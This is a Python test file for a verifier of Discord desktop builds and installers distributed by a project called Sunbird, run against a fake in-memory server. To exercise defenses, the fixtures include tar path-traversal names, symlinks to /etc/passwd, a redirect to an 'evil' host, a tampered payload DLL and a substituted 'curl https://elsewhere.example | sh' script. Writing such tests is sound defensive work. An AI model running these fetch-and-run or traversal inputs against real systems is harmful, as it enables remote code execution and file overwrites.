"""Offline tests with small synthetic fixtures (no real binaries, no network).

Run: python -m unittest discover -s tests -v
The fake sources below copy the *format* of Sunbird's web/discord.json, the sunbird.tools site's
src/lib/discord.ts and Discord's update service, so discovery is tested end to end without the internet.
"""
import builtins, hashlib, io, json, shutil, subprocess, sys, tarfile, tempfile, unittest
import urllib.error
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import phoenix_verify as pv  # noqa: E402

try:
    import brotli
except ImportError:
    brotli = None
SEVENZ = pv.find_7z()
H = lambda b: hashlib.sha256(b).hexdigest()
CDN = "https://development.dl2.discordapp.net/distro/phoenix/development"
MIRROR = "https://dl.redeem.saarland"
RELEASE = "v0.8.1"


def make_tar(entries):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as t:
        for name, data in entries:
            if isinstance(data, tarfile.TarInfo):
                data.name = name
                t.addfile(data)
            else:
                ti = tarfile.TarInfo(name)
                ti.size = len(data)
                t.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


def site_ts(entries):
    """A src/lib/discord.ts in the site's format. entries: [(name, path, sha256)]."""
    mirrored = "\n".join(f"   '{p}':\n      '{h}'," for _, p, h in entries)
    builds = "\n".join(f"   {{ name: '{n}', path: '{p}' }}," for n, p, _ in entries)
    return (f"export const MIRROR = '{MIRROR}';\n\nexport const MIRRORED: Readonly<Record<string, string>> = {{\n"
            f"   'android/1/base.apk': '{'1' * 64}',\n{mirrored}\n}};\n\n"
            f"export const WINDOWS_BUILDS = [\n{builds}\n] as const;\n")


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.sleeps = []

    def fresh_tmp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp, True)

    def distro(self, files, name="full.distro"):
        p = self.tmp / name
        p.write_bytes(brotli.compress(make_tar([(f"files/{n}", b) for n, b in files.items()])))
        return p

    def raw_distro(self, entries):
        p = self.tmp / "raw.distro"
        p.write_bytes(brotli.compress(make_tar(entries)))
        return p


# ------------------------------------------------------------------ safety of unpacking
@unittest.skipUnless(brotli, "brotli not installed")
class Unpacking(Base):
    def test_good_distro_strips_files_root(self):
        root = pv.unpack_distro(pv.Report(), self.distro({"a.txt": b"A", "sub/b.txt": b"B"}), self.tmp)
        self.assertEqual(sorted(pv.tree(root)), ["a.txt", "sub/b.txt"])

    def test_rejects_traversal_absolute_and_drive_paths(self):
        for name in ("../evil.txt", "files/../../evil.txt", "/abs.txt", "C:/x.txt", "\\win.txt"):
            with self.assertRaises(pv.Abort, msg=name):
                pv.unpack_distro(pv.Report(), self.raw_distro([(name, b"x")]), self.tmp)
        self.assertFalse((self.tmp.parent / "evil.txt").exists())

    def test_rejects_links_and_devices(self):
        for kind in (tarfile.SYMTYPE, tarfile.LNKTYPE, tarfile.CHRTYPE, tarfile.FIFOTYPE):
            ti = tarfile.TarInfo()
            ti.type, ti.linkname = kind, "/etc/passwd"
            with self.assertRaises(pv.Abort, msg=kind):
                pv.unpack_distro(pv.Report(), self.raw_distro([("files/l", ti)]), self.tmp)

    def test_not_brotli(self):
        p = self.tmp / "bad.distro"
        p.write_bytes(b"this is not brotli data at all")
        with self.assertRaises(pv.Abort):
            pv.unpack_distro(pv.Report(), p, self.tmp)

    def test_limits(self):
        with mock.patch.object(pv, "MAX_FILES", 2), self.assertRaises(pv.Abort):
            pv.unpack_distro(pv.Report(), self.distro({str(i): b"x" for i in range(5)}), self.tmp)
        with mock.patch.object(pv, "MAX_UNPACKED", 10), self.assertRaises(pv.Abort):
            pv.unpack_distro(pv.Report(), self.distro({"big": b"x" * 100}), self.tmp)

    def test_brotli_missing_message(self):
        with mock.patch.dict(sys.modules, {"brotli": None}), mock.patch.object(pv.shutil, "which", return_value=None):
            with self.assertRaises(pv.Abort) as e:
                pv.brotli_decompress(self.distro({"a": b"A"}), self.tmp / "o.tar")
        self.assertIn("pip install brotli", str(e.exception))


# ------------------------------------------------------------------ small pieces
class Pieces(Base):
    def test_hash_outcomes(self):
        good = H(b"x")
        for ref, want in ((good, "PASS"), (good.upper(), "PASS"), ("0" * 64, "FAIL"), ("zz", "FAIL"), (None, "WARN")):
            r = pv.Report()
            pv.check_hash(r, "T", good, ref)
            self.assertEqual(r.results[0]["status"], want, ref)

    def test_reference_agreement(self):
        a, b = "a" * 64, "b" * 64
        cases = (([a, a], "PASS", a), ([a], "WARN", a), ([a, b], "FAIL", None), ([None], "WARN", None), (["xyz"], "FAIL", None))
        for hashes, status, agreed in cases:
            r = pv.Report()
            got = pv.check_refs(r, "X", [{"source": f"s{i}", "sha256": h} for i, h in enumerate(hashes)])
            self.assertEqual((r.results[0]["status"], got), (status, agreed), hashes)

    def test_http_and_redirect_refused(self):
        with self.assertRaises(pv.Abort):
            pv.get("http://example.com/x", self.tmp / "x")
        with self.assertRaises(pv.Abort):
            pv.fetch_text("http://example.com/x")
        with self.assertRaises(pv.Abort):
            pv.HttpsOnly().redirect_request(None, None, 302, "", {}, "http://evil.example/x")

    def test_missing_local_file(self):
        with self.assertRaises(pv.Abort):
            pv.get(str(self.tmp / "nope"), self.tmp / "x")

    def test_parse_site_and_sums(self):
        items = pv.parse_site_downloads(site_ts([("Windows x64", "desktop/g1/windows-x64-setup.exe", "c" * 64)]))
        self.assertEqual(items, [{"name": "Windows x64", "url": f"{MIRROR}/desktop/g1/windows-x64-setup.exe",
                                  "path": "desktop/g1/windows-x64-setup.exe", "sha256": "c" * 64,
                                  "os": "windows", "arch": "x86_64"}])
        with self.assertRaises(pv.Abort):
            pv.parse_site_downloads("export const SOMETHING_ELSE = 1;")
        sums = pv.parse_sha256sums(f"{'D' * 64}  windows-x64-setup.exe\n{'e' * 64} *other.exe\ngarbage\n")
        self.assertEqual(sums, {"windows-x64-setup.exe": "d" * 64, "other.exe": "e" * 64})

    def test_build_choices(self):
        self.assertEqual(pv.parse_builds("pin, discord-canary"), ["pin", "discord"])   # old names still work
        with self.assertRaises(pv.Abort):
            pv.parse_builds("pin,latest")

    def test_compare_semantics(self):
        h = lambda s: (H(s), len(s))
        dist = {"a.dll": h(b"A"), "b.dll": h(b"B"), "c.dll": h(b"C"), "d.dll": h(b"D"), "empty": h(b"")}
        inst = {"a.dll": h(b"A"), "lib/b.dll": h(b"B"), "c.dll": h(b"C2"), "extra.exe": h(b"E"), "other/empty": h(b"")}
        c = pv.compare(dist, inst)
        self.assertEqual(c["same_path"], 1)
        self.assertEqual(c["moved"], ["b.dll", "empty"])   # an empty file only matches an empty file of the same name
        self.assertEqual(c["differs"], ["c.dll"])
        self.assertEqual(c["missing"], ["d.dll"])
        self.assertEqual(c["installer_only"], ["extra.exe"])

    def test_osslsigncode_parsing(self):
        cases = (("No signature found.", 1, "NotSigned"),
                 ("Subject: /CN=Discord Inc.\nSignature verification: succeeded", 0, "Valid"),
                 ("Signature verification: failed", 1, "Unverified"))
        for text, rc, status in cases:
            with mock.patch.object(pv.os, "name", "posix"), \
                    mock.patch.object(pv.shutil, "which", return_value="/x/osslsigncode"), \
                    mock.patch.object(pv.subprocess, "run", return_value=subprocess.CompletedProcess([], rc, text, "")):
                self.assertEqual(pv.signature(self.tmp)["Status"], status, text)

    def test_signature_outcomes(self):
        cases = (({"Status": "Valid", "Thumbprint": "AB"}, "ab", "PASS"), ({"Status": "Valid", "Thumbprint": "AB"}, "cd", "FAIL"),
                 ({"Status": "Valid", "Subject": "CN=X"}, None, "WARN"), ({"Status": "NotSigned"}, None, "WARN"),
                 ({"Status": "HashMismatch"}, None, "FAIL"), (None, None, "SKIP"))
        for sig, pin, want in cases:
            r = pv.Report()
            with mock.patch.object(pv, "signature", return_value=sig):
                pv.check_signature(r, "I", self.tmp, pin)
            self.assertEqual(r.results[0]["status"], want, (sig, pin))


# ------------------------------------------------------------------ discovery and full runs, per OS
class FakeResponse(io.BytesIO):
    def __init__(self, url, data, status=200, headers=None):
        super().__init__(data)
        self.url, self.status, self.headers = url, status, {"Content-Length": str(len(data)), **(headers or {})}

    def geturl(self):
        return self.url


PLAT, CDN_ARCH = {"windows": "win", "macos": "osx", "linux": "linux"}, {"x86_64": "x64", "aarch64": "arm64"}
GHAPI, RAWGH = "https://api.github.com/repos", "https://raw.githubusercontent.com"
SITE, SERVED_SCRIPT = "https://assets.sunbird.tools", "https://assets.sunbird.tools/plugins/install-discord.sh"
DISCORD_API = "https://discord.com/api/updates/distributions/phoenix/manifests/latest?channel={c}&platform={p}&arch={a}"
OLDEST = {"Discord.exe": b"MZ oldest build", "resources/app.bin": b"oldest resources", "locales/en.pak": b"en"}
# The parts of Sunbird's real install script that phoenix-verify reads (scripts/install-discord.sh).
SCRIPT = """#!/bin/sh
#   curl -fsSL https://assets.sunbird.tools/plugins/install-discord.sh | sh
   site=${SUNBIRD_SITE:-https://assets.sunbird.tools}
      Linux) os=linux platform=linux ;;
      Darwin) os=macos platform=osx ;;
      MINGW* | MSYS* | CYGWIN*) os=windows platform=win ;;
      x86_64 | amd64) arch=x86_64 cdn_arch=x64 ;;
      arm64 | aarch64) arch=aarch64 cdn_arch=arm64 ;;
   builds=$site/discord.json
   [ "$channel" = stable ] || builds=$site/$channel/discord.json
   allowed() { case $1 in https://*.dl2.discordapp.net/distro/phoenix/*) ;; *) return 1 ;; esac; }
   pins=$(curl -fsSL "$builds" 2>/dev/null) || {
      [ "$channel" = stable ] && builds=https://update.sunbird.tools/discord.json &&
         pins=$(curl -fsSL "$builds")
   } || pins=
   for release in stable ptb canary development; do
      manifest=$(curl -fsS "https://discord.com/api/updates/distributions/phoenix/manifests/latest?\
channel=$release&platform=$platform&arch=$cdn_arch" 2>/dev/null) || continue
   done
"""
PAGE = """---
const ASSETS = 'https://assets.sunbird.tools/plugins';
const INSTALL_CMD = `curl -fsSL ${ASSETS}/install-discord.sh | sh`;
---
"""


class FakeWorld:
    """Sunbird, its site, the mirror and Discord as an in-memory HTTPS server, history included.

    Sunbird's manifest history (newest first): a commit pinning 2.0.100825 with 0.1.0.2498 as previous, one
    pinning 0.1.0.2498 alone, and one pinning an older 0.1.0.2383. The site's history: the current installer and
    an older one. The real network code (retries, Range resume, cache, size limits) runs against it.
    `faults[url]` is a list of failures for successive requests: an HTTP status, "timeout", "truncate", "interrupt"."""

    def __init__(self, tmp, os_, arch, prev_files, pin_files, installer_files=None, served_script=None, oldest_files=OLDEST):
        self.tmp, self.data, self.faults, self.requests = tmp, {}, {}, []
        key, plat, cdn_arch = f"{os_}-{arch}", PLAT[os_], CDN_ARCH[arch]
        pin = self.add_distro(f"{CDN}/{plat}/{cdn_arch}/2.0.100825/full.distro", pin_files)
        prev = self.add_distro(f"{CDN}/{plat}/{cdn_arch}/2.0.1/full.distro", prev_files)
        oldest = self.add_distro(f"{CDN}/{plat}/{cdn_arch}/2.0.0/full.distro", oldest_files)
        self.pin, self.prev, self.oldest = pin, prev, oldest
        entry = {"version": "2.0.100825", **pin, "previous": {"version": "0.1.0.2498", **prev}}
        self.manifest = manifest = json.dumps({"desktop": {os_: "2.0.100825"}, "distros": {key: entry}})
        history = [("c" * 40, "2026-12-09", manifest),
                   ("b" * 40, "2026-12-04", json.dumps({"desktop": {os_: "0.1.0.2498"}, "distros": {key: {"version": "0.1.0.2498", **prev}}})),
                   ("a" * 40, "2026-12-01", json.dumps({"desktop": {os_: "0.1.0.2383"}, "distros": {key: {"version": "0.1.0.2383", **oldest}}}))]
        self.data[f"{GHAPI}/sunbird-tools/sunbird/releases/latest"] = json.dumps({"tag_name": RELEASE}).encode()
        self.data[f"{GHAPI}/sunbird-tools/sunbird/commits?sha=main&path=web/discord.json&per_page=100&page=1"] = json.dumps(
            [{"sha": c, "commit": {"committer": {"date": f"{d}T00:00:00Z"}}} for c, d, _ in history]).encode()
        for c, _, body in history:
            self.data[f"{RAWGH}/sunbird-tools/sunbird/{c}/web/discord.json"] = body.encode()
        for ref in ("main", RELEASE, "prerelease"):
            self.data[f"{RAWGH}/sunbird-tools/sunbird/{ref}/web/discord.json"] = manifest.encode()
        for url in (f"{SITE}/discord.json", f"{SITE}/prerelease/discord.json", "https://update.sunbird.tools/discord.json"):
            self.data[url] = manifest.encode()
        for ch in ("stable", "ptb", "canary", "development"):   # Discord's development channel serves Sunbird's pin
            if ch == "development":
                full = {"host_version": [2, 0, 100825], "url": pin["url"], "package_sha256": pin["sha256"]}
            else:
                full = {"host_version": [1, 0, 1], "url": f"{CDN}/{plat}/{cdn_arch}/1.0.1/full.distro", "package_sha256": "f" * 64}
            self.data[DISCORD_API.format(c=ch, p=plat, a=cdn_arch)] = json.dumps({"full": full}).encode()
        self.data[f"{RAWGH}/sunbird-tools/site/main/src/components/Desktop.astro"] = PAGE.encode()
        self.data[f"{RAWGH}/sunbird-tools/sunbird/{RELEASE}/scripts/install-discord.sh"] = SCRIPT.encode()
        self.data[SERVED_SCRIPT] = (served_script or SCRIPT).encode()
        site_now = site_ts([(f"Windows {cdn_arch}", f"desktop/gd033504/windows-{cdn_arch}-setup.exe", "d" * 64)])
        self.installer_url = None
        if installer_files is not None:
            inst = self.make_installer(installer_files)
            path = f"desktop/gd033504/windows-{cdn_arch}-setup.exe"
            h = pv.sha256(inst)
            site_now = site_ts([(f"Windows {cdn_arch}", path, h)])
            self.data[f"{MIRROR}/desktop/gd033504/SHA256SUMS"] = f"{h}  windows-{cdn_arch}-setup.exe\n".encode()
            self.data[f"{MIRROR}/{path}"] = inst.read_bytes()
            self.installer_url, self.installer_sha = f"{MIRROR}/{path}", h
        site_then = site_ts([(f"Windows {cdn_arch}", f"desktop/g0ld/windows-{cdn_arch}-setup.exe", "e" * 64)])
        self.data[f"{RAWGH}/sunbird-tools/site/main/src/lib/discord.ts"] = site_now.encode()
        self.data[f"{GHAPI}/sunbird-tools/site/commits?sha=main&path=src/lib/discord.ts&per_page=100&page=1"] = json.dumps(
            [{"sha": "9" * 40, "commit": {"committer": {"date": "2026-12-08T00:00:00Z"}}},
             {"sha": "8" * 40, "commit": {"committer": {"date": "2026-11-20T00:00:00Z"}}}]).encode()
        self.data[f"{RAWGH}/sunbird-tools/site/{'9' * 40}/src/lib/discord.ts"] = site_now.encode()
        self.data[f"{RAWGH}/sunbird-tools/site/{'8' * 40}/src/lib/discord.ts"] = site_then.encode()

    def make_installer(self, files, name="setup.exe"):
        z = self.tmp / f"{name}-src"
        z.mkdir()
        for n, b in files.items():
            (z / n).parent.mkdir(parents=True, exist_ok=True)
            (z / n).write_bytes(b)
        inst = self.tmp / name
        subprocess.run([SEVENZ, "a", "-tzip", str(inst), str(z / "*")], check=True, capture_output=True)
        return inst

    def add_distro(self, url, files):
        blob = brotli.compress(make_tar([(f"files/{n}", b) for n, b in files.items()]))
        self.data[url] = blob
        return {"url": url, "sha256": H(blob), "size": len(blob)}

    def url_for(self, part):
        return next(u for u in self.data if part in u)

    def urlopen(self, req, timeout):
        url, rng = req.full_url, req.headers.get("Range")
        self.requests.append((url, rng))
        fault = self.faults.get(url, [None]).pop(0) if self.faults.get(url) else None
        if isinstance(fault, int):
            raise urllib.error.HTTPError(url, fault, "injected", {"Retry-After": "7"} if fault == 429 else {}, None)
        if fault == "timeout":
            raise urllib.error.URLError(TimeoutError("timed out"))
        if fault == "interrupt":
            raise KeyboardInterrupt
        if url not in self.data:
            raise urllib.error.HTTPError(url, 404, "Not Found", {}, None)
        body, status = self.data[url], 200
        if rng:
            start = int(rng.split("=")[1].rstrip("-"))
            body, status = body[start:], 206
        if fault == "truncate":
            return FakeResponse(url, body[: len(body) // 2], status, {"Content-Length": str(len(body))})
        return FakeResponse(url, body, status)

    def patch(self, test):
        for name, fn in (("_urlopen", self.urlopen), ("tls_info", lambda host: {"host": host}), ("SLEEP", test.sleeps.append)):
            p = mock.patch.object(pv, name, fn)
            p.start()
            test.addCleanup(p.stop)
        return self


OLD = {"Discord.exe": b"MZ old build", "resources/app.bin": b"old resources", "locales/en.pak": b"en"}
NEW = {"Discord.exe": b"MZ new build", "resources/app.bin": b"new resources", "locales/en.pak": b"en"}


@unittest.skipUnless(brotli and SEVENZ, "needs brotli and 7-Zip")
class Runs(Base):
    def cli(self, *args):
        out = self.tmp / "out"
        code = pv.main([*args, "--out", str(out)])
        report = json.loads((out / "report.json").read_text("utf-8"))
        return code, report, (out / "report.md").read_text("utf-8")

    @staticmethod
    def statuses(report, check):
        return [r["status"] for r in report["results"] if check in r["check"]]

    @staticmethod
    def best(report):
        return [r for r in report["results"] if r["check"].endswith("best match")][0]

    def test_windows_installer_matches_previous_build(self):
        for arch in pv.ARCHES:
            with self.subTest(arch=arch), mock.patch.object(pv, "signature", return_value=None):
                self.fresh_tmp()
                FakeWorld(self.tmp, "windows", arch, OLD, NEW, installer_files=OLD).patch(self)
                code, rep, md = self.cli("--os", "windows", "--arch", arch)
                self.assertEqual(code, 0, md)
                self.assertEqual(self.best(rep)["status"], "PASS")
                self.assertIn("build previous", self.best(rep)["detail"])
                name = f"Installer Windows {CDN_ARCH[arch]}"
                self.assertEqual(self.statuses(rep, f"{name} published"), ["PASS"])   # site + mirror SHA256SUMS agree
                self.assertEqual(self.statuses(rep, f"{name} SHA-256"), ["PASS"])
                self.assertEqual(self.statuses(rep, "Build pin 2.0.100825 published"), ["PASS"])   # Sunbird x2 + Discord agree
                self.assertIn("<details><summary>File comparison: Windows", md)
                self.assertIn("Get-FileHash", md)

    def test_tampered_installer_is_flagged(self):
        evil = {**OLD, "Discord.exe": b"MZ modified", "extra/payload.dll": b"??"}
        FakeWorld(self.tmp, "windows", "x86_64", OLD, NEW, installer_files=evil).patch(self)
        _, rep, _ = self.cli("--os", "windows", "--arch", "x86_64")
        self.assertEqual(self.best(rep)["status"], "WARN")
        comp = rep["comparisons"]["Windows x64 vs build previous"]
        self.assertEqual(comp["differs"], ["Discord.exe"])
        self.assertEqual(comp["installer_only"], ["extra/payload.dll"])

    def test_wrong_published_hash_fails(self):
        w = FakeWorld(self.tmp, "windows", "x86_64", OLD, NEW, installer_files=OLD)
        w.data[f"{MIRROR}/desktop/gd033504/SHA256SUMS"] = f"{'0' * 64}  windows-x64-setup.exe\n".encode()
        w.patch(self)
        code, rep, _ = self.cli("--os", "windows", "--arch", "x86_64")
        self.assertEqual(code, 1)
        self.assertIn("FAIL", self.statuses(rep, "Installer Windows x64 published hashes"))

    def test_corrupted_download_fails(self):
        w = FakeWorld(self.tmp, "linux", "x86_64", OLD, NEW)
        w.data[w.url_for("2.0.100825/full")] = b"not the published bytes"
        w.patch(self)
        code, rep, _ = self.cli("--os", "linux", "--arch", "x86_64", "--builds", "pin")
        self.assertEqual(code, 1)
        self.assertEqual(self.statuses(rep, "Build pin SHA-256"), ["FAIL"])

    def test_macos_and_linux_check_builds_and_install_script(self):
        for os_ in ("macos", "linux"):
            for arch in pv.ARCHES:
                with self.subTest(os=os_, arch=arch):
                    self.fresh_tmp()
                    FakeWorld(self.tmp, os_, arch, OLD, NEW).patch(self)
                    code, rep, md = self.cli("--os", os_, "--arch", arch)
                    self.assertEqual(code, 0, md)
                    self.assertEqual(self.statuses(rep, "install-discord.sh served"), ["PASS"])
                    self.assertEqual(self.statuses(rep, "SHA-256"), ["PASS", "PASS"])
                    self.assertEqual(rep["plan"]["installers"], [])

    def test_changed_install_script_warns(self):
        FakeWorld(self.tmp, "linux", "x86_64", OLD, NEW, served_script="curl https://elsewhere.example | sh\n").patch(self)
        _, rep, _ = self.cli("--os", "linux", "--arch", "x86_64", "--no-download")
        self.assertEqual(self.statuses(rep, "install-discord.sh served"), ["WARN"])

    def test_discord_channel_build_and_metadata_only(self):
        FakeWorld(self.tmp, "windows", "x86_64", OLD, NEW, installer_files=OLD).patch(self)
        _, rep, _ = self.cli("--os", "windows", "--arch", "x86_64", "--builds", "discord", "--no-download")
        chosen = [b["id"] for b in rep["plan"]["builds"] if not b["candidate"]]
        self.assertEqual(chosen, ["pin", "discord-stable"])     # Discord's development channel serves the pin's URL
        self.assertEqual(sorted(b["id"] for b in rep["plan"]["builds"] if b["candidate"]), ["h3", "previous"])
        self.assertEqual(self.statuses(rep, "Downloads"), ["SKIP"])
        self.assertEqual(rep["artifacts"], {})

    def test_offline_sources_are_reported_not_fatal(self):
        w = FakeWorld(self.tmp, "windows", "x86_64", OLD, NEW, installer_files=OLD)
        w.data = {k: v for k, v in w.data.items() if not any(h in k for h in ("assets.sunbird", "update.sunbird", "discord.com"))}
        w.patch(self)
        code, rep, _ = self.cli("--os", "windows", "--arch", "x86_64", "--no-download")
        self.assertEqual(code, 0)
        self.assertTrue(any("assets.sunbird.tools" in n for n in rep["plan"]["notes"]))
        self.assertEqual(self.statuses(rep, "Build pin 2.0.100825 published"), ["WARN"])   # one source left

    def test_sunbird_sources_disagreeing_is_noted(self):
        w = FakeWorld(self.tmp, "linux", "x86_64", OLD, NEW)
        url = f"{RAWGH}/sunbird-tools/sunbird/{RELEASE}/web/discord.json"
        m = json.loads(w.data[url])
        m["distros"]["linux-x86_64"]["url"] = f"{CDN}/linux/x64/9.9.9/full.distro"
        w.data[url] = json.dumps(m).encode()
        w.patch(self)
        _, rep, _ = self.cli("--os", "linux", "--arch", "x86_64", "--no-download")
        self.assertTrue(any("different pin build" in n for n in rep["plan"]["notes"]))

    def test_save_edit_and_rerun_plan(self):
        FakeWorld(self.tmp, "windows", "x86_64", OLD, NEW, installer_files=OLD).patch(self)
        plan_path = self.tmp / "plan.json"
        self.assertEqual(pv.main(["--os", "windows", "--arch", "x86_64", "--save-plan", str(plan_path),
                                  "--out", str(self.tmp / "o")]), 0)
        plan = json.loads(plan_path.read_text("utf-8"))
        plan["builds"] = [b for b in plan["builds"] if b["id"] == "previous"]      # a person edits the plan
        plan_path.write_text(json.dumps(plan), "utf-8")
        code, rep, _ = self.cli("--plan", str(plan_path))
        self.assertEqual(list(rep["comparisons"]), ["Windows x64 vs build previous"])
        self.assertEqual(code, 0)

    def test_guided_mode_with_stop(self):
        FakeWorld(self.tmp, "linux", "x86_64", OLD, NEW).patch(self)
        # own file, os, arch, channel, builds, versions, installer, download, confirm, run plan, step 1 continue, step 2 stop
        answers = iter(["", "linux", "x86_64", "stable", "pin", "", "y", "y", "y", "r", "", "q"])
        with mock.patch.object(builtins, "input", lambda *_: next(answers)), \
                mock.patch.object(pv.sys.stdin, "isatty", return_value=True):
            code, rep, md = self.cli()
        self.assertEqual(code, 130)
        self.assertEqual(rep["overall"], "STOPPED")
        self.assertIn("rerun with --plan", md)

    def test_guided_mode_skip_step(self):
        FakeWorld(self.tmp, "linux", "x86_64", OLD, NEW).patch(self)
        # defaults for os/arch/channel, both builds, no install script, download, confirm, run, skip pin, continue rest
        answers = iter(["", "", "", "", "pin,previous", "", "n", "y", "y", "r", "s", "", ""])
        with mock.patch.object(builtins, "input", lambda *_: next(answers)), \
                mock.patch.object(pv.sys.stdin, "isatty", return_value=True), \
                mock.patch.object(pv, "detect", return_value=("linux", "x86_64")):
            _, rep, _ = self.cli()
        self.assertEqual([r["status"] for r in rep["results"] if r["check"] == "Build pin"], ["SKIP"])
        self.assertEqual(self.statuses(rep, "Build previous SHA-256"), ["PASS"])

    def test_non_interactive_without_os_errors(self):
        with mock.patch.object(pv.sys.stdin, "isatty", return_value=False), self.assertRaises(SystemExit):
            pv.main(["--out", str(self.tmp / "o")])


if __name__ == "__main__":
    unittest.main()
